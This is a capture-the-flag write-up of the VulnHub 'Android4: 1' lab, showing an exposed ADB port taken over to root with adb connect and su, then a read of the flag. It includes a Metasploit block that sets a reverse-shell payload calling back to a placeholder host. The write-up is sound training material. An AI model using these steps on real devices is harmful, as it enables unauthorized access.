# Android4: 1 — Exposed ADB to Root

Author: Gresa Hisa

## Box and Download

| Item | Details |
|---|---|
| Box | Android4: 1 |
| Creator | Touhid Shaikh |
| Platform | VulnHub |
| Release | 4 April 2018 |
| OS | Android 4.4 |
| Difficulty listed | Beginner |
| Format | VirtualBox OVA |
| Listed size | 815 MB |
| Networking | DHCP |

- [Official box page](https://www.vulnhub.com/entry/android4-1,233/)
- [OVA mirror listed by VulnHub](https://download.vulnhub.com/android4/Android4.ova)
- [Alternative download listed by VulnHub](https://drive.google.com/open?id=1utFJbAZvUSsLKZgeX5U8cl6lztMppre9)

The listing was checked while preparing this document. The OVA itself was not downloaded or tested. VulnHub reports testing with VirtualBox 5.x; compatibility with other versions was not verified.

Published checksums:

```text
MD5:  12427B60675486FDE168DFA3D266C0F7
SHA1: E9146B9434EF4ED81C41BD0B305151E39C2AC678
```

For example, check the downloaded file on Windows:

```powershell
Get-FileHash .\Android4.ova -Algorithm SHA1
```

These legacy checksums help compare the download against the listing; they are not modern cryptographic proof of authenticity. Link readers to the original box page rather than rehosting its appliance in the write-up repository.

## Overview

The saved lab notes describe connecting to an exposed Android Debug Bridge service on TCP 5555, opening a shell, switching to root with su, and reading the flag.

> This walkthrough is reconstructed from the supplied command notes. No fresh exploitation was performed. Full scan output, a recorded target IP, and shell transcripts were not retained. The notes record a flag value; verification commands below are clearly identified as additions.

## Suggested Lab Setup

Import the OVA into VirtualBox and place it on an isolated lab network reachable from the assessment VM. Use DHCP to obtain a target address. Confirm that the selected network provides DHCP rather than assuming every internal network does.

The actual address is represented below as TARGET_IP. It must be replaced with the address assigned to this VM.

## 1. Enumeration

Original scan command, with the placeholder made shell-friendly:

```bash
TARGET_IP='192.168.56.101' # Example only: replace with the actual lab address.
nmap -A -p 1-65535 "$TARGET_IP"
```

This requests all TCP ports, plus Nmap's aggressive detection features. The saved notes do not preserve the output, so this report does not invent a complete service inventory.

The next recorded step targets the ADB endpoint on port 5555.

## 2. Install ADB

```bash
sudo apt-get install adb
```

ADB supplies a command-line interface to supported Android debugging functions. General ADB documentation: [Android Developers — Android Debug Bridge](https://developer.android.com/tools/adb).

## 3. Connect and Open a Shell

```bash
adb connect "$TARGET_IP":5555
adb shell
```

An optional verification step, added for reproducibility, is to run the following before opening the shell:

```bash
adb devices
```

If multiple devices are connected, select the intended lab target explicitly:

```bash
adb -s "$TARGET_IP":5555 shell
```

These selection commands are additions, not retained output from the original run.

## 4. Switch to Root

Inside the Android shell, the recorded command is:

```sh
su root
```

The notes then proceed to the root flag directory. To explicitly verify the current identity during a rerun, use:

```sh
id
```

A root identity would include uid=0. That output is an expected verification criterion, not a retained transcript.

The documented path relies on the lab permitting this transition. It is not evidence of a kernel exploit or a general technique that grants root on ordinary Android devices.

## 5. Read the Flag

```sh
cd /data/root
ls
cat flag.txt
```

Recorded flag:

```text
ANDROID{u_GOT_root_buddy}
```

## 6. Additional Metasploit Notes

The source document also lists a module path, a Linux x86 reverse-shell payload, and a hardcoded target index. It includes no resulting session output.

Those commands are not necessary for the recorded direct ADB route. They are retained here as an unverified alternative idea rather than presented as a successful second exploit. Module availability, option names, architecture, and target numbering would need to be checked in the installed framework before use.

## Findings

| Observation from notes | Security implication | Evidence limit |
|---|---|---|
| Network ADB connection used | Debug interface was reachable for the recorded workflow | Authentication settings and complete connection output not retained |
| Shell followed by su root | Lab permitted a route to privileged access | No identity transcript retained |
| Flag read from /data/root | Notes record access to the challenge objective | Reconstructed rather than freshly verified |

## Defensive Lessons

- Debugging services are sensitive management interfaces.
- Restrict network access to debugging endpoints and disable them when unnecessary.
- Avoid production images that allow an unprivileged shell to transition freely to root.
- Verify authentication and authorization directly rather than assuming a port number implies a particular security configuration.
- Preserve scan output, connection results, and identity checks when documenting a lab.

## Detailed Reproduction Guide

The following expands the short original notes into a repeatable workflow. Setup, discovery, diagnostics, and evidence capture in this section are reconstructed guidance, not additional actions claimed from the original run.

### A. Importing and Networking the VM

1. Download Android4.ova from the official listing above.
2. Compare its checksum with the published value before importing.
3. In VirtualBox, use the appliance import function and select the OVA. Review the imported settings.
4. While both VMs are powered off, attach Android4 and Kali to the same host-only network with DHCP enabled. A host-only network includes the host; it avoids placing the target directly on the ordinary LAN.
5. Ensure the virtual network cable is connected for each guest. Remove unintended additional network adapters from the target.
6. Boot the target and allow Android to finish starting. Boot Kali.
7. Take a baseline snapshot so the challenge can be restored after testing.

The publisher reports testing on VirtualBox 5.x. Modern hosts, CPU architectures, or hypervisor versions may need different settings; the notes do not establish compatibility with every system. Do not reinstall or modify the target merely because its Android screen is locked—the network service is the route described in this lab.

Kali can use a separate temporary NAT adapter for package installation if needed. Keep the vulnerable target on the intended lab network and check which Kali interface belongs to that network.

### B. Discover the Target Address

On Kali:

```bash
ip -br addr
ip route
```

Identify the address and subnet associated with the lab adapter. For example, if Kali's lab address is 192.168.56.100/24, the corresponding subnet is 192.168.56.0/24. Do not assume these example addresses match the imported appliance.

A discovery command for that example lab subnet is:

```bash
sudo nmap -sn 192.168.56.0/24
```

Compare the discovered hosts with the host-only adapter, Kali, and the target's virtual MAC address in VirtualBox. A DHCP lease listing is another way to identify the appliance. The original notes do not record which discovery method was used.

Set the address only after identifying the target:

```bash
TARGET_IP='192.168.56.101' # Replace with the identified Android VM.
ping -c 4 "$TARGET_IP"
```

A failed ping does not necessarily mean the VM is down. Test the relevant TCP port and inspect the lab network configuration before drawing that conclusion.

### C. Preserve Enumeration Results

The original command was an aggressive scan of TCP ports 1–65535. For a reproduction, retain the output:

```bash
mkdir -p evidence
nmap -A -p 1-65535 "$TARGET_IP" -oA evidence/android4-enumeration
```

This creates normal text, XML, and grepable-format output files. The command requests OS/version detection, default scripts, and traceroute as part of -A. Some features may need privileges; record any warnings instead of silently treating an incomplete feature as successful.

Then inspect the ADB endpoint more specifically:

```bash
nmap -sV -p 5555 "$TARGET_IP" -oN evidence/android4-adb-port.txt
```

| Result | Interpretation |
|---|---|
| open | A TCP service accepted the probe; confirm its actual protocol |
| closed | The endpoint was reachable but no service accepted the connection |
| filtered | Filtering or another network condition prevented a definitive response |

The command notes lead to ADB, but retain no original port table. The reproduction should preserve its own findings instead of copying an invented scan transcript. An open port alone does not establish unauthenticated debugging access.

### D. Understand the ADB Connection

ADB has three relevant components: the command-line client on Kali, a local server coordinating connections, and the adbd daemon on the Android device. The local ADB server normally uses TCP 5037; that is different from the target endpoint at TARGET_IP:5555.

Before connecting:

```bash
adb version
adb start-server
adb connect "$TARGET_IP":5555
adb devices -l
```

Look for the intended network serial, usually the address and port. A state of device indicates an ADB connection, but does not by itself establish full boot completion or root access.

Use explicit selection for all further device operations:

```bash
adb -s "$TARGET_IP":5555 shell
```

If authentication is required, respect the lab's authorization flow. The saved notes do not establish that all Android builds expose ADB without authorization. This deliberately vulnerable image should not be used to generalize about ordinary phones.

### E. Verify the Shell and Root Transition

After entering the Android shell, use these added inspection commands:

```sh
id
pwd
getprop ro.build.version.release
getprop ro.product.cpu.abi
```

They identify the current user, working directory, reported Android release, and primary ABI. Record actual values; do not replace them with expected examples.

Next use the original transition:

```sh
su root
id
```

Compare the identity before and after. Root is identified by numeric user ID zero. A changed prompt alone is weaker evidence than the identity output.

This step is a privileged-user transition allowed by the lab configuration. The notes contain no exploit for bypassing a password prompt, exploiting the kernel, or gaining root when su is denied. If the transition fails, record the failure and verify that the correct appliance and snapshot are in use.

### F. Locate and Capture the Flag

Once root is verified:

```sh
cd /data/root
pwd
ls -la
cat flag.txt
```

The original notes record ANDROID{u_GOT_root_buddy}. File names on this filesystem are case-sensitive. If the command fails, inspect the directory listing rather than guessing a different name or claiming success.

To retain a transcript, start a terminal recording on Kali before connecting:

```bash
script -q evidence/android4-session.txt
```

Run the ADB workflow interactively. When finished, exit the root shell, exit the Android shell, and finally exit the recording shell. Depending on the su implementation, more than one exit may be required. Check the prompt to avoid confusing the Kali shell with the Android shell.

### G. Troubleshooting

| Symptom | First checks |
|---|---|
| Target absent from discovery | Correct shared lab network, DHCP enabled, guest booted, virtual cable connected |
| Port 5555 closed | Correct IP, finished boot, intended appliance/snapshot; do not assume a firewall bypass is needed |
| Connection times out | Address, route, network separation, filtering, and target state |
| ADB reports offline | Allow boot to finish; disconnect and reconnect the selected target |
| More than one device/emulator | Use adb -s with the serial shown by adb devices -l |
| Unauthorized state | Inspect the authorized lab console/debugging approval state; do not treat it as a successful shell |
| su missing or denied | Verify image and snapshot; this write-up has no fallback privilege exploit |
| Flag permission denied | Check id and the path before claiming root |

A selected-device reconnect can be attempted from Kali:

```bash
adb disconnect "$TARGET_IP":5555
adb connect "$TARGET_IP":5555
adb devices -l
```

If the local ADB server is stuck, restarting it is an additional diagnostic:

```bash
adb kill-server
adb start-server
adb connect "$TARGET_IP":5555
```

Restarting the server affects other ADB sessions managed by that local server. It does not grant authorization or fix an unavailable target service.

### H. Interpreting the Metasploit Commands

The source notes included:

```text
use exploit/android/adb/adb_server_exec
set RHOST <TARGET_IP>
set RPORT 5555
set LHOST <YOUR_IP>
set payload linux/x86/shell_reverse_tcp
set TARGET 1
```

This block was not accompanied by successful output and is not a verified recipe. In particular, a numeric target index must not be assumed to mean x86 across module versions.

For a future lab review, inspect the installed framework before running anything:

```text
search adb_server_exec
info
show options
show targets
show payloads
```

Select a module first if required by the console context. Inspect the actual required options instead of assuming RHOST versus RHOSTS, target numbering, or payload compatibility. Any callback address must be reachable from the target through the lab network.

The direct ADB shell already provides the recorded route to the flag. A reverse shell is a separate access method, not a prerequisite for completing that route. No successful Metasploit session is claimed here.

### I. Evidence and Completion Checklist

| Stage | What to retain on a reproduction |
|---|---|
| Appliance identity | Source URL, filename, checksum comparison |
| Network setup | Adapter mode, subnet, and target identification |
| Enumeration | Exact command and saved output |
| ADB connection | Selected serial and connection state |
| Initial shell | id output before privilege transition |
| Root | id output after su |
| Objective | Flag path and recorded contents |
| Session closure | Disconnect and restore/shut down target |

The original notes retain the core commands and flag. The remaining checklist explains how to improve documentation on a future run; it is not a claim that those artifacts already exist.

## Session Cleanup

After leaving the device shell:

```bash
adb disconnect "$TARGET_IP":5555
```

Shut down the target or restore the baseline snapshot. Disconnecting the client does not disable the target's exposed debugging service.

## Sources and Attribution

- [VulnHub — Android4: 1](https://www.vulnhub.com/entry/android4-1,233/): appliance metadata, download links, checksums, and stated flag directory.
- [Android Developers — ADB](https://developer.android.com/tools/adb): tool reference.
- The exploitation sequence and recorded flag above come from the supplied personal lab notes. No additional steps from third-party walkthroughs are claimed as work completed in this lab.

---

<div align="center">

**Author / Gresa Hisa**

</div>
